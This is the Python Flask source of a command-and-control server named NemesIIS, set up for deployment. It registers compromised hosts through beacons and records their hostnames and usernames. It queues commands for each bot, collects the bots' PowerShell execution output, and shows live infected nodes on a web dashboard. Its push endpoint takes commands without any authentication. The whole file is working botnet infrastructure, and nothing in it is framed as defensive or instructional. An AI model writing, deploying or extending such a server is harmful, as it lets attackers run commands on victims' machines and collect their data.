#!/usr/bin/env python3
# app.py — NemesIIS C2 server. Render-ready, no task token.
# Render start: gunicorn -w 2 -k gthread --threads 8 -b 0.0.0.0:$PORT app:app
# Local start:  python app.py   (binds 0.0.0.0:5000)

import json, os, sqlite3, time
from flask import Flask, request, jsonify, Response

DB_PATH       = os.environ.get("DB_PATH", "nodes.db")
BEACON_WINDOW = 300

app = Flask(__name__)

def _conn():
    c = sqlite3.connect(DB_PATH, timeout=10)
    c.execute("PRAGMA journal_mode=WAL")
    return c

def _init():
    with _conn() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS nodes(
            id TEXT PRIMARY KEY, host TEXT, user TEXT,
            first_seen REAL, last_seen REAL, tasks TEXT DEFAULT '[]')""")
        c.execute("""CREATE TABLE IF NOT EXISTS results(
            id INTEGER PRIMARY KEY AUTOINCREMENT, node TEXT, ts REAL, output TEXT)""")

_init()

# ---------------------------------------------------------------------------
# health
# ---------------------------------------------------------------------------
@app.route("/health")
def health():
    return "ok"

# ---------------------------------------------------------------------------
# beacon ingest — bots POST here every 30s
# ---------------------------------------------------------------------------
@app.route("/beacon", methods=["POST"])
def beacon():
    j = request.get_json(silent=True) or {}
    nid = request.form.get("id") or j.get("id")
    if not nid:
        return "", 400
    now = time.time()
    with _conn() as c:
        c.execute("""INSERT INTO nodes(id,host,user,first_seen,last_seen)
                     VALUES(?,?,?,?,?)
                     ON CONFLICT(id) DO UPDATE SET
                       last_seen=excluded.last_seen,
                       host=excluded.host,
                       user=excluded.user""",
                  (nid, request.form.get("host",""), request.form.get("user",""), now, now))
    return "ok"

# ---------------------------------------------------------------------------
# task drain — bot polls here, queue is cleared on read
# ---------------------------------------------------------------------------
@app.route("/task/<nid>", methods=["GET"])
def task(nid):
    with _conn() as c:
        row = c.execute("SELECT tasks FROM nodes WHERE id=?", (nid,)).fetchone()
        if not row:
            return jsonify([])
        tasks = json.loads(row[0])
        c.execute("UPDATE nodes SET tasks='[]' WHERE id=?", (nid,))
    return jsonify(tasks)

# ---------------------------------------------------------------------------
# result sink — bot posts iex output here
# ---------------------------------------------------------------------------
@app.route("/result", methods=["POST"])
def result():
    nid = request.form.get("id", "")
    out = request.form.get("output", "")
    with _conn() as c:
        c.execute("INSERT INTO results(node,ts,output) VALUES(?,?,?)",
                  (nid, time.time(), out[:8192]))
    return "ok"

@app.route("/results")
def results():
    with _conn() as c:
        rows = c.execute("SELECT node,ts,output FROM results ORDER BY ts DESC LIMIT 100").fetchall()
    return jsonify([{"node": r[0], "ts": r[1], "output": r[2]} for r in rows])

# ---------------------------------------------------------------------------
# push — no token, anyone with the URL can queue a task
# ---------------------------------------------------------------------------
@app.route("/push", methods=["POST"])
def push():
    nid = request.args.get("nid")
    cmds = request.get_json(silent=True) or []
    if isinstance(cmds, str):
        cmds = [cmds]
    with _conn() as c:
        row = c.execute("SELECT tasks FROM nodes WHERE id=?", (nid,)).fetchone()
        if not row:
            return "", 404
        c.execute("UPDATE nodes SET tasks=? WHERE id=?",
                  (json.dumps(json.loads(row[0]) + cmds), nid))
    return "queued"

# ---------------------------------------------------------------------------
# count / nodes — used by console.py live counter
# ---------------------------------------------------------------------------
@app.route("/count")
def count():
    now = time.time()
    with _conn() as c:
        live  = c.execute("SELECT COUNT(*) FROM nodes WHERE last_seen > ?",
                          (now - BEACON_WINDOW,)).fetchone()[0]
        total = c.execute("SELECT COUNT(*) FROM nodes").fetchone()[0]
    return jsonify({"live": live, "total": total, "window": BEACON_WINDOW})

@app.route("/nodes")
def nodes():
    now = time.time()
    with _conn() as c:
        rows = c.execute("SELECT id,host,user,last_seen FROM nodes "
                         "ORDER BY last_seen DESC LIMIT 500").fetchall()
    return jsonify([{"id": r[0], "host": r[1], "user": r[2], "last_seen": r[3],
                     "age": round(now - r[3], 1),
                     "live": (now - r[3]) < BEACON_WINDOW} for r in rows])

# ---------------------------------------------------------------------------
# dashboard
# ---------------------------------------------------------------------------
DASH = """<!doctype html><html><head><meta charset=utf-8><title>nemesiis</title>
<style>
body{background:#111;color:#ddd;font:13px/1.5 ui-monospace,monospace;padding:16px}
h1{font-size:15px;color:#9f9;font-weight:normal;margin:0 0 8px}
table{width:100%;border-collapse:collapse;margin-top:10px}
td,th{padding:4px 8px;border-bottom:1px solid #222;text-align:left;font-weight:normal}
th{color:#777}.live{color:#9f9}.dead{color:#555}
.pre{white-space:pre-wrap;font-size:12px;color:#aaa;max-width:640px;word-break:break-all}
</style></head><body>
<h1>nemesiis — live <span id=l>0</span> / total <span id=t>0</span></h1>
<table><thead><tr><th>host</th><th>user</th><th>age(s)</th><th>status</th></tr></thead>
<tbody id=b></tbody></table>
<h1 style="margin-top:24px">recent output</h1>
<table><thead><tr><th>node</th><th>output</th></tr></thead><tbody id=r></tbody></table>
<script>
async function tick(){
  try{
    const c=await (await fetch('/count')).json();
    l.textContent=c.live; t.textContent=c.total;
    const n=await (await fetch('/nodes')).json();
    b.innerHTML=n.map(x=>`<tr><td>${x.host||''}</td><td>${x.user||''}</td><td>${x.age}</td>
      <td class=${x.live?'live':'dead'}>${x.live?'LIVE':'stale'}</td></tr>`).join('');
    const rr=await (await fetch('/results')).json();
    r.innerHTML=rr.slice(0,20).map(x=>`<tr><td>${(x.node||'').slice(0,10)}</td>
      <td class=pre>${(x.output||'').replace(/[<>&]/g,c=>({'<':'&lt;','>':'&gt;','&':'&amp;'}[c]))}</td></tr>`).join('');
  }catch(e){}
}
setInterval(tick,3000);tick();
</script></body></html>"""

@app.route("/")
def dash():
    return Response(DASH, mimetype="text/html")

# ---------------------------------------------------------------------------
if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, threaded=True)
